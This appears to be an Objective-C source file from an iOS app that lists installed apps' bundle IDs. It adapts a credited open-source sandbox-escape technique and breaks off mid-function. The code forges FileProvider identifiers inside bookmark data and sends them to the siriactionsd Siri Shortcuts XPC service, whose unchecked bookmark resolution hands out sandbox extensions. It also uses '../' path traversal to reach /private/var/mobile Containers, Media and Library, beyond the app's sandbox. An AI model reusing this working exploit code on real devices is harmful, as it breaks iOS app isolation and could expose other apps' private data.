//
//  HotdogCore.m
//  包名与图标 (AppIDList)
//
//  Minimal, read-only app enumeration built on the hotd0g sandbox technique
//  by Simon Münch (lostfnm), https://github.com/lostfnm/hotd0g
//  (GPL-3.0-or-later), adapted from the implementation in WQ Files by
//  kolbicz, https://github.com/kolbicz/WQFiles (GPL-3.0).
//
//  Only the parts needed to obtain a sandbox-extension grant for the app
//  container folders and list them are kept, renamed ail_*; the bookmark
//  surgery is kept faithful to upstream. This app only reads application
//  list metadata (container identifier -> bundle ID). It never reads other
//  apps' data contents. See LICENSE (GPL-3.0) in the repository root.
//
//  How it works (upstream summary): siriactionsd vends
//  com.apple.siri.VoiceShortcuts.xpc, whose -resolveBookmarkData: turns a
//  caller-supplied bookmark into a sandbox extension without the access
//  check its siblings have. Forging the FileProvider identifier makes
//  PhotosFileProvider resolve a "../" traversal into
//  /private/var/mobile/Containers, and LocalStorage resolve fid=<inode>.
//  No jailbreak, no TrollStore, no App Group or Siri entitlement required;
//  the signature's application-identifier must match the installed
//  bundle ID (signing must not change the bundle ID).
//

#import "HotdogCore.h"
#import <objc/message.h>
#import <TargetConditionals.h>
#import <dlfcn.h>
#import <dirent.h>
#import <errno.h>
#import <fcntl.h>
#import <string.h>
#import <sys/stat.h>
#import <libkern/OSByteOrder.h>
#import <unistd.h>

@class FPSandboxingURLWrapper;

#define AILLocalized(x) (x)
#define AILLocalizedFormat(...) [NSString stringWithFormat:__VA_ARGS__]

// Diagnostic log sink: lines go to the array the caller is collecting.
static NSMutableArray<NSString *> *gAILLog;
static void ail_log(NSString *format, ...) NS_FORMAT_FUNCTION(1, 2);
static void ail_log(NSString *format, ...)
{
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    NSLog(@"%@", line);
    @synchronized ([HotdogCore class]) {
        if (gAILLog && gAILLog.count < 400) [gAILLog addObject:line];
    }
}

// Bundle ID the Siri Shortcuts service sees for this app, derived from the
// signature's application-identifier (TEAMID.bundle.id) or signing identifier.
static NSString *AILSiriClientBundleID(NSString *appID, NSString *signing)
{
    if (appID.length) {
        NSRange dot = [appID rangeOfString:@"."];
        if (dot.location != NSNotFound && dot.location + 1 < appID.length) {
            return [appID substringFromIndex:dot.location + 1];
        }
        return appID;
    }
    return signing;
}
static BOOL AILSiriIDLooksLikeSignulous(NSString *seen) { (void)seen; return NO; }



#import <dlfcn.h>
#import <dirent.h>
#import <errno.h>
#import <fcntl.h>
#import <string.h>
#import <sys/stat.h>
#import <libkern/OSByteOrder.h>
#import <unistd.h>

// Forward-declared only: we never build a FileProvider object, we read the
// wrapper the daemon returns by KVC, so the framework need not be linked.
@class FPSandboxingURLWrapper;

// The daemon's reply carries three arguments. A bare (id) reply block yields a
// misleading INTERRUPTED error, so the signature must match exactly.
@protocol AILHDVoiceShortcuts <NSObject>
- (void)getVoiceShortcutsWithCompletion:(void (^)(NSArray *shortcuts, NSError *error))completion;
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(FPSandboxingURLWrapper *wrapper, NSData *bookmark, NSError *error))completion;
@end

// NSXPCConnection's initializer and accessors are marked unavailable on iOS,
// though the class and its machinery are present. Calling them through this
// locally-declared protocol (which carries no availability) compiles and runs,
// the way the original reaches them dynamically.
@protocol AILHDXPCConnection <NSObject>
- (instancetype)initWithMachServiceName:(NSString *)name options:(NSUInteger)options;
@property (readwrite, retain) NSXPCInterface *remoteObjectInterface;
- (void)setInterruptionHandler:(void (^)(void))handler;
- (void)setInvalidationHandler:(void (^)(void))handler;
- (id)remoteObjectProxyWithErrorHandler:(void (^)(NSError *error))handler;
- (void)resume;
- (void)invalidate;
@end

@protocol AILHDXPCInterface <NSObject>
+ (id)interfaceWithProtocol:(Protocol *)protocol;
- (void)setClasses:(NSSet<Class> *)classes forSelector:(SEL)sel argumentIndex:(NSUInteger)arg ofReply:(BOOL)ofReply;
- (NSSet<Class> *)classesForSelector:(SEL)sel argumentIndex:(NSUInteger)arg ofReply:(BOOL)ofReply;
@end


static NSRecursiveLock *ail_hd_lock(void)
{
    static NSRecursiveLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSRecursiveLock new]; });
    return lock;
}

static NSString *gHDStatus = @"not probed yet";
static CFAbsoluteTime gHDLastConnectFailure;
static CFAbsoluteTime gHDLastCarrierAttempt;
static BOOL gHDConnected;
// Bumped by ail_hotdog_reset. A connection attempt publishes what it found
// only if this is unchanged since it began (review Dec 19), so a probe that
// was running when the route changed can't install a connection or a
// failure afterwards. Guarded by ail_hd_lock.
static uint64_t gHDConnectGeneration;
// Why the last attempt failed, for callers that waited for it.
static NSString *gHDLastConnectDetail;
// The service answered the connection test (resolving a bookmark to 包名与图标'
// own temp folder) with EPERM. Seen on iOS 15.8.8 after many grants across
// launches: it then refuses everything until it is restarted (a device
// restart does that); a fresh 包名与图标 launch doesn't help.
static BOOL gHDServiceRefused;
// Why siriactionsd refuses 包名与图标, when the signature is the reason (see
// ail_hd_identity_check); nil when it isn't, or not checked yet.
static NSString *gHDIdentityProblem;
static BOOL gHDCarrierSearched;
// The last full carrier search ran to the end and found none; cleared when
// a carrier is installed and on reset.
static BOOL gHDCarrierSearchFailed;
static NSData *gCarrierBM;
static NSString *gCarrierBlob;
static NSMutableDictionary<NSString *, NSNumber *> *gHDFailedPaths;

// A short negative cache: a folder that just failed is retried after a few
// seconds (a picker result, a cold daemon). It must not retry 200 containers
// per scan while the signature or carrier is broken.
static const NSTimeInterval kAILHDFailureRetry __attribute__((unused)) = 6.0;
static const NSTimeInterval kAILHDConnectRetry __attribute__((unused)) = 5.0;
// The automatic carrier search (bookmarks of several folders and one XPC
// call) finds nothing on a device without iCloud Drive, however often it is
// asked. The folder retry above made it run every few seconds of activity.
static const NSTimeInterval kAILHDCarrierSearchRetry __attribute__((unused)) = 300.0;

#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR
static void ail_hd_set_status(NSString *status)
{
    NSRecursiveLock *lock = ail_hd_lock();
    [lock lock];
    gHDStatus = [status copy] ?: @"unknown";
    [lock unlock];
}
#endif

NSString *ail_hotdog_status(void)
{
    NSRecursiveLock *lock = ail_hd_lock();
    [lock lock];
    NSString *status = [gHDStatus copy] ?: @"unknown";
    [lock unlock];
    return status;
}

#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR
static BOOL ail_hd_path_recently_failed(NSString *path)
{
    NSRecursiveLock *lock = ail_hd_lock();
    [lock lock];
    NSNumber *at = gHDFailedPaths[path];
    BOOL recent = at && CFAbsoluteTimeGetCurrent() - at.doubleValue < kAILHDFailureRetry;
    [lock unlock];
    return recent;
}

static void ail_hd_note_failure(NSString *path)
{
    NSRecursiveLock *lock = ail_hd_lock();
    [lock lock];
    if (!gHDFailedPaths) gHDFailedPaths = [NSMutableDictionary new];
    if (gHDFailedPaths.count > 2048) [gHDFailedPaths removeAllObjects];
    gHDFailedPaths[path] = @(CFAbsoluteTimeGetCurrent());
    [lock unlock];
}

#endif

static void ail_hd_clear_failures(void)
{
    NSRecursiveLock *lock = ail_hd_lock();
    [lock lock];
    [gHDFailedPaths removeAllObjects];
    gHDLastConnectFailure = 0;
    gHDLastCarrierAttempt = 0;
    [lock unlock];
}

#pragma mark - one connection attempt at a time

// Concurrent health checks, listings and grants each used to probe the
// service on their own: two successes left two live connections, and a late
// failure marked hotd0g disconnected after another caller had connected
// (review Dec 19). Now one attempt runs and the others wait for its result.
// The gate is held only to start and finish an attempt, never during the
// XPC wait itself, and never while ail_hd_lock is held.
static BOOL gHDConnecting;   // guarded by the gate

static NSCondition *ail_hd_connect_gate(void)
{
    static NSCondition *gate;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ gate = [NSCondition new]; });
    return gate;
}

static __attribute__((unused)) uint64_t ail_hd_generation(void)
{
    NSRecursiveLock *lock = ail_hd_lock();
    [lock lock];
    uint64_t generation = gHDConnectGeneration;
    [lock unlock];
    return generation;
}

// `settled` says what is already known: 1 connected, 0 failed recently (no
// new attempt yet), -1 neither. It is asked again after waiting for the
// attempt in flight, so a waiter takes that attempt's result.
static __attribute__((unused)) BOOL ail_hd_connect_single(int (^settled)(void), BOOL (^attempt)(void))
{
    NSCondition *gate = ail_hd_connect_gate();
    [gate lock];
    while (gHDConnecting) [gate wait];
    int known = settled();
    if (known >= 0) {
        [gate unlock];
        return known == 1;
    }
    gHDConnecting = YES;
    [gate unlock];
    BOOL ok = NO;
    @try {
        ok = attempt();
    } @finally {
        [gate lock];
        gHDConnecting = NO;
        [gate broadcast];
        [gate unlock];
    }
    return ok;
}

// Takes the current connection out (called with ail_hd_lock held) and closes
// it (called without). Device code only; no-ops on the Mac.
static id ail_hd_take_connection(void);
static void ail_hd_close_connection(id connection);

#pragma mark - sandbox extension primitives (resolved like worse_query does)

#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR
static int64_t ail_hd_consume(const char *token)
{
    typedef int64_t (*consume_fn)(const char *);
    static consume_fn consume;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ consume = (consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume"); });
    return consume ? consume(token) : -1;
}

static void ail_hd_release(int64_t handle)
{
    typedef int (*release_fn)(int64_t);
    static release_fn release;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ release = (release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release"); });
    if (release && handle >= 0) release(handle);
}

// The extra extensions a reply carries were consumed and never released.
// The kernel limits how many extensions a process holds, and WQAccess keeps
// its own grants under that (192); these weren't counted, so with them on
// every reply (iOS 15.8.8) grants started failing after a few hundred
// folders. Keep the most recent ones and release the oldest.
static void ail_hd_hold_extra(int64_t handle, NSString *kind)
{
    if (handle < 0) return;
    static NSMutableArray<NSNumber *> *held;
    static NSUInteger seen;
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ held = [NSMutableArray new]; lock = [NSLock new]; });
    [lock lock];
    if (seen++ == 0) ail_log(@"hotdog: replies carry an extra %@ extension; keeping at most 32 of them", kind);
    [held addObject:@(handle)];
    NSMutableArray<NSNumber *> *old = [NSMutableArray new];
    while (held.count > 32) { [old addObject:held.firstObject]; [held removeObjectAtIndex:0]; }
    [lock unlock];
    for (NSNumber *h in old) ail_hd_release(h.longLongValue);
}

static int64_t ail_hd_consume_scope(NSData *scope)
{
    if (!scope.length) return -1;
    NSMutableData *z = [scope mutableCopy];
    char nul = 0;
    [z appendBytes:&nul length:1];
    return ail_hd_consume((const char *)z.bytes);
}

#endif

#if TARGET_OS_IPHONE && !TARGET_OS_SIMULATOR
// A path is usable after a token when it can be opened or listed. The daemon
// may answer with a parent (a "../" traversal), so compare by trying the
// request, not by trusting the reply's URL spelling.
static BOOL ail_hd_openable(NSString *path)
{
    const char *p = path.fileSystemRepresentation;
    if (!p) return NO;
    DIR *d = opendir(p);
    if (d) { closedir(d); return YES; }
    int fd = open(p, O_RDONLY | O_CLOEXEC | O_NONBLOCK);
    if (fd >= 0) { close(fd); return YES; }
    return NO;
}
#endif

#pragma mark - routes

static NSString *const kContainersRoot = @"/private/var/mobile/Containers";
static NSString *const kMediaRoot = @"/private/var/mobile/Media";
static NSString *const kLibraryRoot = @"/private/var/mobile/Library";
static NSString *const kMobileRoot = @"/private/var/mobile";
static NSString *const kPhotosProvider = @"com.apple.mobileslideshow.PhotosFileProvider";
static NSString *const kLocalStorageProvider = @"com.apple.FileProvider.LocalStorage";

static NSString *ail_hd_norm(NSString *path)
{
    // Standardize first, then add /private. On some releases
    // -stringByStandardizingPath returns the /var/... spelling; prefixing first
    // would then leave "/private/var/..." as "/var/..." (or vice versa), and
    // every supported-path test would fail silently. WQAccess's wq_norm uses
    // the same order for the same reason.
    NSString *p = (path ?: @"").stringByStandardizingPath;
    if ([p hasPrefix:@"/var/"]) p = [@"/private" stringByAppendingString:p];
    return p;
}

static BOOL ail_hd_under(NSString *path, NSString *root)
{
    return [path isEqualToString:root] || [path hasPrefix:[root stringByAppendingString:@"/"]];
}

BOOL ail_hotdog_supports(NSString *path)
{
    NSString *canonical = ail_hd_norm(path);
    BOOL supported = [canonical isEqualToString:kMobileRoot] ||
                     ail_hd_under(canonical, kContainersRoot) ||
                     ail_hd_under(canonical, kMediaRoot) ||
                     ail_hd_under(canonical, kLibraryRoot);
    // A path under mobile that normalization turned into an unsupported
    // spelling is exactly the bug that made hotd0g skip silently on iOS 18.
    if (!supported && ([canonical hasPrefix:@"/private/var/mobile"] || [canonical hasPrefix:@"/var/mobile"]))
        ail_log(@"hotdog: %@ (canonical %@) is outside the reachable roots", path, canonical);
    return supported;
}

// PhotosFileProvider's own tree sits four levels under Containers. Climbing
// out with "../" reaches Containers (4), the mobile home (5), Media (5, then
// into Media) and Library (5, then into Library).
static __attribute__((unused)) NSString *ail_hd_photos_item(NSString *canonical)
{
    if ([canonical isEqualToString:kMobileRoot]) return @"../../../../..";
    if ([canonical isEqualToString:kMediaRoot]) return @"../../../../../Media";
    if ([canonical hasPrefix:[kMediaRoot stringByAppendingString:@"/"]])
        return [@"../../../../../Media" stringByAppendingString:[canonical substringFromIndex:kMediaRoot.length]];
    if ([canonical isEqualToString:kLibraryRoot]) return @"../../../../../Library";
    if ([canonical hasPrefix:[kLibraryRoot stringByAppendingString:@"/"]])
        return [@"../../../../../Library" stringByAppendingString:[canonical substringFromIndex:kLibraryRoot.length]];
    if ([canonical isEqualToString:kContainersRoot]) return @"../../../..";
    if ([canonical hasPrefix:[kContainersRoot stringByAppendingString:@"/"]])
        return [@"../../../../" stringByAppendingString:[canonical substringFromIndex:kContainersRoot.length + 1]];
    return nil;
}

// Directory children as full paths. Kept separate so the host fixtures can
// check that a listing is never returned as bare names (the bug that made
// every app-container grant fail with "no token" on iOS 18.5).
// The entries of an open folder, without "." and "..". Names are converted
// as wq_list_each does; one that can't be (not valid UTF-8) is counted in
// *skipped, not dropped without a word (review Dec 19). A readdir error is
// reported in *readError instead of looking like the end of the folder.
static __attribute__((unused)) NSArray<NSString *> *ail_hd_read_names(DIR *dir, NSUInteger *skipped, int *readError)
{
    NSMutableArray<NSString *> *names = [NSMutableArray array];
    NSFileManager *fm = NSFileManager.defaultManager;
    *skipped = 0;
    *readError = 0;
    for (;;) {
        errno = 0;
        struct dirent *entry = readdir(dir);
        if (!entry) { *readError = errno; break; }
        if ((entry->d_namlen == 1 && entry->d_name[0] == '.') ||
            (entry->d_namlen == 2 && entry->d_name[0] == '.' && entry->d_name[1] == '.')) continue;
        NSString *name = [fm stringWithFileSystemRepresentation:entry->d_name length:entry->d_namlen];
        if (name.length) [names addObject:name];
        else (*skipped)++;
    }
    return names;
}

static __attribute__((unused)) NSArray<NSString *> *ail_hd_child_paths(NSString *dir, NSArray<NSString *> *names)
{
    NSMutableArray<NSString *> *children = [NSMutableArray arrayWithCapacity:names.count];
    for (NSString *name in names) {
        if (!name.length) continue;
        [children addObject:[dir stringByAppendingPathComponent:name]];
    }
    [children sortUsingSelector:@selector(compare:)];
    return children;
}

#pragma mark - bookmark blob surgery

// A bookmark (NSURL bookmark data) is a header, a body of length-typed records,
// and a table of contents mapping keys to record offsets. We read one key's
// record (the FileProvider identifier, key 0x2070) and rebuild the blob with
// that one record replaced, preserving every other record and the TOC chain.

static uint32_t ail_bm_read32(NSData *d, NSUInteger off, BOOL *ok)
{
    if (off + 4 > d.length) { *ok = NO; return 0; }
    uint32_t v = 0;
    [d getBytes:&v range:NSMakeRange(off, 4)];
    return OSSwapLittleToHostInt32(v);
}

// Record offset for a TOC key, or UINT32_MAX. Walks the whole TOC chain.
static uint32_t ail_bm_key_offset(NSData *bm, NSUInteger hdr, uint32_t key)
{
    BOOL ok = YES;
    uint32_t tocOff = ail_bm_read32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next = ail_bm_read32(bm, t + 12, &ok);
        uint32_t count = ail_bm_read32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = ail_bm_read32(bm, e, &ok);
            uint32_t o = ail_bm_read32(bm, e + 4, &ok);
            if (!ok) break;
            if (k == key) return o;
        }
        tocOff = next;
    }
    return UINT32_MAX;
}

// Appends one record, 4-byte aligned, and returns its new offset (from hdr).
static uint32_t ail_bm_append(NSMutableData *body, uint32_t type, const void *data, uint32_t len)
{
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    uint32_t off = (uint32_t)body.length;
    uint32_t l = OSSwapHostToLittleInt32(len), t = OSSwapHostToLittleInt32(type);
    [body appendBytes:&l length:4];
    [body appendBytes:&t length:4];
    if (len) [body appendBytes:data length:len];
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    return off;
}

// Re-emits the record at oldOff into body, following array records (0x0601)
// which hold child offsets, and substituting the one leaf we are replacing.
static uint32_t ail_bm_emit(NSData *src, NSUInteger hdr, uint32_t oldOff,
                           NSMutableData *body, NSMutableDictionary *memo,
                           uint32_t leafOldOff, NSData *leaf, uint32_t leafType, BOOL *bad)
{
    if (*bad) return 0;
    if (oldOff == leafOldOff && leaf)
        return ail_bm_append(body, leafType, leaf.bytes, (uint32_t)leaf.length);
    NSNumber *seen = memo[@(oldOff)];
    // An array that names itself or one it sits in (a damaged saved
    // bookmark) would recurse until the stack ran out, on every grant.
    if ((id)seen == (id)kCFNull) { *bad = YES; return 0; }
    if (seen) return seen.unsignedIntValue;

    BOOL ok = YES;
    NSUInteger base = hdr + oldOff;
    uint32_t len = ail_bm_read32(src, base, &ok);
    uint32_t type = ail_bm_read32(src, base + 4, &ok);
    if (!ok || base + 8 + len > src.length) { *bad = YES; return 0; }

    uint32_t newOff;
    if (type == 0x0601) {
        memo[@(oldOff)] = (id)kCFNull;   // being emitted
        NSMutableArray *children = [NSMutableArray array];
        for (uint32_t i = 0; i + 4 <= len; i += 4) {
            uint32_t c = ail_bm_read32(src, base + 8 + i, &ok);
            if (!ok) { *bad = YES; return 0; }
            [children addObject:@(ail_bm_emit(src, hdr, c, body, memo, leafOldOff, leaf, leafType, bad))];
            if (*bad) return 0;
        }
        NSMutableData *offs = [NSMutableData data];
        for (NSNumber *n in children) {
            uint32_t v = OSSwapHostToLittleInt32(n.unsignedIntValue);
            [offs appendBytes:&v length:4];
        }
        newOff = ail_bm_append(body, 0x0601, offs.bytes, (uint32_t)offs.length);
    } else {
        newOff = ail_bm_append(body, type, (const uint8_t *)src.bytes + base + 8, len);
    }
    memo[@(oldOff)] = @(newOff);
    return newOff;
}

// Raw bytes of the record a TOC key points at. Nil when the key is absent.
static NSData *ail_bm_record(NSData *bm, uint32_t key)
{
    BOOL ok = YES;
    uint32_t hdr = ail_bm_read32(bm, 12, &ok);
    if (!ok) return nil;
    uint32_t off = ail_bm_key_offset(bm, hdr, key);
    if (off == UINT32_MAX) return nil;
    NSUInteger base = hdr + off;
    uint32_t len = ail_bm_read32(bm, base, &ok);
    if (!ok || base + 8 + len > bm.length) return nil;
    return [bm subdataWithRange:NSMakeRange(base + 8, len)];
}

// Full rebuild replacing ONE TOC key's record wholesale (new bytes and type).
// A key the bookmark doesn't have is refused, or added to the first TOC when
// `add` is set.
static NSData *ail_bm_rebuild_adding(NSData *src, uint32_t key, NSData *newRec, uint32_t newType, BOOL add)
{
    BOOL ok = YES;
    uint32_t hdr = ail_bm_read32(src, 12, &ok);
    if (!ok || hdr < 16 || hdr > src.length) return nil;
    uint32_t targetOff = ail_bm_key_offset(src, hdr, key);
    if (targetOff == UINT32_MAX && !(add && newRec.length)) return nil;

    NSMutableArray *tocIDs = [NSMutableArray array], *tocEntries = [NSMutableArray array];
    uint32_t tocOff = ail_bm_read32(src, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t tid = ail_bm_read32(src, t + 8, &ok), next = ail_bm_read32(src, t + 12, &ok);
        uint32_t count = ail_bm_read32(src, t + 16, &ok);
        if (!ok || count > 256) return nil;
        NSMutableArray *ents = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = ail_bm_read32(src, e, &ok), o = ail_bm_read32(src, e + 4, &ok);
            if (!ok) return nil;
            [ents addObject:@[@(k), @(o)]];
        }
        [tocIDs addObject:@(tid)];
        [tocEntries addObject:ents];
        tocOff = next;
    }
    if (!tocIDs.count) return nil;
    if (targetOff == UINT32_MAX) {
        // Before the first larger key: real bookmarks list them in order.
        // No record sits at UINT32_MAX, so the entry stands for newRec.
        NSMutableArray *first = tocEntries[0];
        if (first.count >= 256) return nil;
        NSUInteger at = 0;
        while (at < first.count && [first[at][0] unsignedIntValue] < key) at++;
        [first insertObject:@[@(key), @(UINT32_MAX)] atIndex:at];
    }

    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];       // offset 0 reserved for the first-TOC pointer
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray *newEntries = [NSMutableArray array];
    for (NSArray *ents in tocEntries) {
        NSMutableArray *ne = [NSMutableArray array];
        for (NSArray *kv in ents) {
            uint32_t o = [kv[1] unsignedIntValue];
            uint32_t n = ail_bm_emit(src, hdr, o, body, memo, targetOff, newRec, newType, &bad);
            if (bad) return nil;
            [ne addObject:@[kv[0], @(n)]];
        }
        [newEntries addObject:ne];
    }

    NSMutableArray *tocOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < newEntries.count; i++) {
        while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
        [tocOffsets addObject:@(body.length)];
        NSArray *ne = newEntries[i];
        uint32_t count = (uint32_t)ne.count, size = 20 + count * 12 - 8;
        uint32_t magic = 0xfffffffe, tid = [tocIDs[i] unsignedIntValue], next = 0, v;
        v = OSSwapHostToLittleInt32(size);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(magic); [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(tid);   [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(next);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(count); [body appendBytes:&v length:4];
        for (NSArray *kv in ne) {
            v = OSSwapHostToLittleInt32([kv[0] unsignedIntValue]); [body appendBytes:&v length:4];
            v = OSSwapHostToLittleInt32([kv[1] unsignedIntValue]); [body appendBytes:&v length:4];
            v = 0; [body appendBytes:&v length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tocOffsets.count; i++) {
        uint32_t nextOff = OSSwapHostToLittleInt32([tocOffsets[i + 1] unsignedIntValue]);
        [body replaceBytesInRange:NSMakeRange([tocOffsets[i] unsignedIntValue] + 12, 4) withBytes:&nextOff length:4];
    }
    uint32_t firstTOC = OSSwapHostToLittleInt32([tocOffsets[0] unsignedIntValue]);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTOC length:4];

    NSMutableData *out = [NSMutableData dataWithBytes:src.bytes length:hdr];
    [out appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)out.length);
    [out replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return out;
}

static __attribute__((unused)) NSData *ail_bm_rebuild(NSData *src, uint32_t key, NSData *newRec, uint32_t newType)
{
    return ail_bm_rebuild_adding(src, key, newRec, newType, NO);
}

// The same bookmark without its sandbox extensions (keys 0xf080 read-write,
// 0xf081 read-only). On iOS 16, siriactionsd consumes the extension in every
// bookmark it resolves and never releases it: after about 240 the kernel logs
// "exhausted sandbox memory capacity; may be leaking extensions" and the
// daemon refuses everything until it restarts. Our carrier (包名与图标' own
// Documents) and the probe (our tmp) carry one; the daemon needs neither to
// resolve a FileProvider item or to answer. Unchanged when there is none.
static __attribute__((unused)) NSData *ail_bm_without_extensions(NSData *src)
{
    BOOL ok = YES;
    uint32_t hdr = ail_bm_read32(src, 12, &ok);
    if (!ok || hdr < 16 || hdr > src.length) return src;
    if (ail_bm_key_offset(src, hdr, 0xf080) == UINT32_MAX && ail_bm_key_offset(src, hdr, 0xf081) == UINT32_MAX) return src;
    NSMutableArray *tocIDs = [NSMutableArray array], *tocEntries = [NSMutableArray array];
    uint32_t tocOff = ail_bm_read32(src, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t tid = ail_bm_read32(src, t + 8, &ok), next = ail_bm_read32(src, t + 12, &ok);
        uint32_t count = ail_bm_read32(src, t + 16, &ok);
        if (!ok || count > 256) return src;
        NSMutableArray *ents = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = ail_bm_read32(src, e, &ok), o = ail_bm_read32(src, e + 4, &ok);
            if (!ok) return src;
            if (k == 0xf080 || k == 0xf081) continue;
            [ents addObject:@[@(k), @(o)]];
        }
        [tocIDs addObject:@(tid)];
        [tocEntries addObject:ents];
        tocOff = next;
    }
    if (!tocIDs.count) return src;
    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray *newEntries = [NSMutableArray array];
    for (NSArray *ents in tocEntries) {
        NSMutableArray *ne = [NSMutableArray array];
        for (NSArray *kv in ents) {
            uint32_t n = ail_bm_emit(src, hdr, [kv[1] unsignedIntValue], body, memo, UINT32_MAX, nil, 0, &bad);
            if (bad) return src;
            [ne addObject:@[kv[0], @(n)]];
        }
        [newEntries addObject:ne];
    }
    NSMutableArray *tocOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < newEntries.count; i++) {
        while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
        [tocOffsets addObject:@(body.length)];
        NSArray *ne = newEntries[i];
        uint32_t count = (uint32_t)ne.count, size = 20 + count * 12 - 8;
        uint32_t magic = 0xfffffffe, tid = [tocIDs[i] unsignedIntValue], next = 0, v;
        v = OSSwapHostToLittleInt32(size);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(magic); [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(tid);   [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(next);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(count); [body appendBytes:&v length:4];
        for (NSArray *kv in ne) {
            v = OSSwapHostToLittleInt32([kv[0] unsignedIntValue]); [body appendBytes:&v length:4];
            v = OSSwapHostToLittleInt32([kv[1] unsignedIntValue]); [body appendBytes:&v length:4];
            v = 0; [body appendBytes:&v length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tocOffsets.count; i++) {
        uint32_t nextOff = OSSwapHostToLittleInt32([tocOffsets[i + 1] unsignedIntValue]);
        [body replaceBytesInRange:NSMakeRange([tocOffsets[i] unsignedIntValue] + 12, 4) withBytes:&nextOff length:4];
    }
    uint32_t firstTOC = OSSwapHostToLittleInt32([tocOffsets[0] unsignedIntValue]);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTOC length:4];
    NSMutableData *out = [NSMutableData dataWithBytes:src.bytes length:hdr];
    [out appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)out.length);
    [out replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return out;
}

// What the daemon is sent: folder requests without extensions
// (WQHotdogKeepExtensions=1 keeps them, for tests); iOS 16.4.1, 17.3.1 and
// 18.5 leak every one they get. The startup probe (a bookmark of our tmp)
// keeps its own on every version: on 17.3.1 siriactionsd reads through it
// and refuses without ("deny(1) file-read-data .../tmp", EPERM), and an
// EPERM here must only ever mean a stuck service. One per launch.
static __attribute__((unused)) NSData *ail_hd_outgoing_bookmark(NSData *bm, BOOL probe)
{
    static BOOL keep;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        keep = [NSUserDefaults.standardUserDefaults boolForKey:@"WQHotdogKeepExtensions"];
    });
    if (keep || probe) return bm;
    NSData *stripped = ail_bm_without_extensions(bm);
    static dispatch_once_t logged;
    if (stripped.length != bm.length)
        dispatch_once(&logged, ^{ ail_log(@"hotdog: sending bookmarks without their sandbox extension (%lu -> %lu bytes), so siriactionsd has none to leak", (unsigned long)bm.length, (unsigned long)stripped.length); });
    return stripped;
}

#pragma mark - the carrier bookmark

// A real FileProvider bookmark supplies the opaque prefix the daemon expects.
// The vulnerable resolve path does not recheck it against the replacement
// provider/domain/item, so a bookmark from LocalStorage ("On My iPhone") is
// just as usable as one from CloudDocs.
static NSString *const kAILHotdogCarrierPref = @"AILHotdogCarrierBookmark.v1";

// The blob is base64 and may itself contain "/", so split at the provider
// ("/com.") instead of taking the second "/"-separated component.
static BOOL ail_hd_parse_fp_blob(NSString *fpid, NSString **outBlob)
{
    if (![fpid isKindOfClass:NSString.class] || ![fpid hasPrefix:@"fp:/"]) return NO;
    NSRange provider = [fpid rangeOfString:@"/com." options:0 range:NSMakeRange(4, fpid.length - 4)];
    if (provider.location != NSNotFound && provider.location > 4) {
        NSString *blob = [fpid substringWithRange:NSMakeRange(4, provider.location - 4)];
        if (blob.length) { if (outBlob) *outBlob = blob; return YES; }
    }
    NSArray<NSString *> *parts = [fpid componentsSeparatedByString:@"/"];
    if (parts.count >= 4 && [parts[1] length]) {
        if (outBlob) *outBlob = parts[1];
        return YES;
    }
    return NO;
}

// Validate and split a bookmark's FileProvider identifier (key 0x2070).
static BOOL ail_hd_carrier_from_bookmark(NSData *b, NSData **outBM, NSString **outBlob)
{
    if (!b.length) return NO;
